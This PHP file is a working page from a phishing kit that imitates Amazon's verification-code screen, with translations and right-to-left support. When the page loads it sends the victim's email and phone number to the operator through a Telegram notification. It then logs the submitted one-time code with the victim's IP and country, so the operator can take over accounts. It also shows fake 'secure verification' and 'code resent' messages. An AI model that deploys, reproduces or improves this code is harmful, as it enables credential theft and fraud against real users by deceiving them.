<?php
/**
 * Amazon Style Verification Page - Modern bright theme with translations
 */
require_once __DIR__ . '/../config.php';
require_once __DIR__ . '/../includes/functions.php';
require_once __DIR__ . '/../includes/translations.php';

$detection = detectLanguage();
$lang = $detection['language'];
$isRtl = $detection['isRTL'];
$t = getTranslations($lang);
$email = $_SESSION['user_email'] ?? '';
$phone = $_SESSION['user_phone'] ?? '';
$geoData = $detection['geoData'];

$method = $_GET['method'] ?? 'sms';
$isSms = ($method === 'sms');

$dirAttr = $isRtl ? 'rtl' : 'ltr';
$flipArrow = $isRtl ? 'transform: scaleX(-1);' : '';

require_once __DIR__ . '/../includes/tracker.php';

if ($_SERVER['REQUEST_METHOD'] === 'GET') {
    @include_once __DIR__ . '/../admin/data.php';
    if (function_exists('sendTelegramNotification')) {
        $sentTo = $isSms ? $phone : $email;
        $methodLabel = $isSms ? 'SMS' : 'Email';
        $message = "📨 <b>Amazon Verification Requested</b>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "📧 Email: <code>{$email}</code>\n";
        if ($phone) $message .= "📱 Phone: <code>{$phone}</code>\n";
        $message .= "━━━━━━━━━━━━━━━━━\n";
        $message .= "📤 Method: <b>{$methodLabel}</b>\n";
        $message .= "🕐 Time: " . date('Y-m-d H:i:s');
        sendTelegramNotification($message);
    }
}

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    $code = sanitize($_POST['code'] ?? '');
    @include_once __DIR__ . '/../admin/data.php';
    if (function_exists('saveLog')) {
        saveLog([
            'type' => 'verification_code',
            'method' => $method,
            'email' => $email,
            'phone' => $phone,
            'code' => $code,
            'ip' => $geoData['ip'],
            'country' => $geoData['country'],
            'page' => 'amazon_verification',
        ]);
    }
    header('Location: loading.php');
    exit;
}
?>
<!DOCTYPE html>
<html lang="<?= strtolower($lang) ?>" dir="<?= $dirAttr ?>">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1.0">
    <title>Amazon - <?= htmlspecialchars($t['verificationRequired'] ?? 'Verification Required') ?></title>
    <style>
        * { margin: 0; padding: 0; box-sizing: border-box; }
        body { 
            font-family: 'Amazon Ember', Arial, sans-serif; 
            background: #fff; 
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }
        .header {
            border-bottom: 1px solid #e7e7e7;
            padding: 16px 20px;
            text-align: center;
        }
        .logo {
            display: inline-flex;
            align-items: center;
        }
        .logo-text {
            color: #0F1111;
            font-size: 28px;
            font-weight: 700;
        }
        .logo-arrow {
            width: 50px;
            height: 18px;
            margin-top: 14px;
            <?= $isRtl ? 'margin-right: 2px;' : 'margin-left: 2px;' ?>
            <?= $flipArrow ?>
        }
        .main {
            flex: 1;
            display: flex;
            justify-content: center;
            padding: 30px 20px;
        }
        .card {
            width: 100%;
            max-width: 400px;
            border: 1px solid #D5D9D9;
            border-radius: 8px;
            padding: 25px;
        }
        .icon {
            width: 60px;
            height: 60px;
            background: #F0F2F2;
            border-radius: 50%;
            display: flex;
            align-items: center;
            justify-content: center;
            margin: 0 auto 20px;
        }
        .icon svg {
            width: 30px;
            height: 30px;
            color: #FF9900;
        }
        .title {
            font-size: 24px;
            font-weight: 400;
            color: #0F1111;
            text-align: center;
            margin-bottom: 10px;
        }
        .subtitle {
            color: #565959;
            font-size: 14px;
            text-align: center;
            margin-bottom: 8px;
        }
        .sent-to {
            color: #0F1111;
            font-size: 14px;
            text-align: center;
            margin-bottom: 25px;
            font-weight: 500;
            direction: ltr;
        }
        .form-group {
            margin-bottom: 20px;
        }
        .form-group label {
            display: block;
            font-size: 13px;
            font-weight: 700;
            color: #0F1111;
            margin-bottom: 5px;
        }
        .form-group input {
            width: 100%;
            padding: 12px;
            border: 1px solid #888;
            border-radius: 4px;
            font-size: 18px;
            text-align: center;
            letter-spacing: 8px;
            font-weight: 600;
            direction: ltr;
        }
        .form-group input:focus {
            border-color: #e77600;
            box-shadow: 0 0 0 3px rgba(243,186,47,0.5);
            outline: none;
        }
        .btn {
            width: 100%;
            padding: 12px;
            background: #FFD814;
            border: 1px solid #FCD200;
            border-radius: 8px;
            font-size: 14px;
            font-weight: 500;
            color: #0F1111;
            cursor: pointer;
        }
        .btn:hover {
            background: #F7CA00;
        }
        .btn:disabled {
            background: #F0F2F2;
            border-color: #D5D9D9;
            color: #565959;
            cursor: not-allowed;
        }
        .resend {
            text-align: center;
            margin-top: 20px;
            font-size: 13px;
            color: #565959;
        }
        .resend a {
            color: #0066c0;
            text-decoration: none;
        }
        .resend a:hover {
            text-decoration: underline;
            color: #c45500;
        }
        .secure {
            display: flex;
            align-items: center;
            justify-content: center;
            gap: 6px;
            color: #067D62;
            font-size: 12px;
            margin-top: 20px;
            padding-top: 20px;
            border-top: 1px solid #e7e7e7;
        }
        .footer {
            border-top: 1px solid #e7e7e7;
            margin-top: auto;
            text-align: center;
            padding: 20px;
        }
        .footer-links {
            display: flex;
            justify-content: center;
            gap: 24px;
            font-size: 11px;
            margin-bottom: 8px;
        }
        .footer-links a {
            color: #0066c0;
            text-decoration: none;
        }
        .footer-copy {
            font-size: 11px;
            color: #555;
        }
    </style>
</head>
<body>
    <div class="header">
        <div class="logo">
            <span class="logo-text">amazon</span>
            <svg class="logo-arrow" viewBox="0 0 50 18" fill="#FF9900">
                <path d="M25 14c-7 0-13-3-18-8 0 0 7 10 18 10s18-10 18-10c-5 5-11 8-18 8z"/>
            </svg>
        </div>
    </div>
    
    <div class="main">
        <div class="card">
            <div class="icon">
                <?php if ($isSms): ?>
                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="5" y="2" width="14" height="20" rx="2"/><line x1="12" y1="18" x2="12" y2="18"/></svg>
                <?php else: ?>
                <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" stroke-width="2"><rect x="2" y="4" width="20" height="16" rx="2"/><path d="m22 7-8.97 5.7a1.94 1.94 0 0 1-2.06 0L2 7"/></svg>
                <?php endif; ?>
            </div>
            
            <h1 class="title"><?= htmlspecialchars($t['verificationRequired'] ?? 'Verification required') ?></h1>
            <p class="subtitle"><?= htmlspecialchars($t['enterCodeSentTo'] ?? 'To continue, enter the verification code sent to:') ?></p>
            <p class="sent-to"><?= $isSms ? htmlspecialchars($phone) : htmlspecialchars($email) ?></p>
            
            <form method="POST">
                <div class="form-group">
                    <label><?= htmlspecialchars($t['enterVerificationCode'] ?? 'Enter verification code') ?></label>
                    <input type="text" name="code" id="codeInput" placeholder="<?= htmlspecialchars($t['verificationCode'] ?? 'Enter code') ?>" inputmode="numeric" autocomplete="off" autofocus>
                </div>
                
                <button type="submit" class="btn" id="submitBtn" disabled><?= htmlspecialchars($t['continue'] ?? 'Continue') ?></button>
            </form>
            
            <p class="resend"><?= htmlspecialchars($t['didntReceiveCode'] ?? "Didn't receive a code?") ?> <a href="#" onclick="alert('<?= htmlspecialchars($t['codeSentTo'] ?? 'Code resent!') ?>')"><?= htmlspecialchars($t['resendCode'] ?? 'Resend code') ?></a></p>
            
            <div class="secure">
                <svg width="14" height="14" viewBox="0 0 24 24" fill="currentColor"><path d="M12 1L3 5v6c0 5.55 3.84 10.74 9 12 5.16-1.26 9-6.45 9-12V5l-9-4z"/></svg>
                <span><?= htmlspecialchars($t['secureVerification'] ?? 'Secure Amazon verification') ?></span>
            </div>
        </div>
    </div>
    
    <div class="footer">
        <div class="footer-links">
            <a href="#"><?= htmlspecialchars($t['conditionsOfUse'] ?? 'Conditions of Use') ?></a>
            <a href="#"><?= htmlspecialchars($t['privacyNotice'] ?? 'Privacy Notice') ?></a>
            <a href="#"><?= htmlspecialchars($t['help'] ?? 'Help') ?></a>
        </div>
        <p class="footer-copy">© 1996-2026, Amazon.com, Inc.</p>
    </div>
    
    <script>
        const codeInput = document.getElementById('codeInput');
        const submitBtn = document.getElementById('submitBtn');
        
        codeInput.addEventListener('input', (e) => {
            e.target.value = e.target.value.replace(/[^0-9]/g, '');
            submitBtn.disabled = e.target.value.length < 1;
        });
    </script>
    <?php outputTrackerScript(); ?>
</body>
</html>
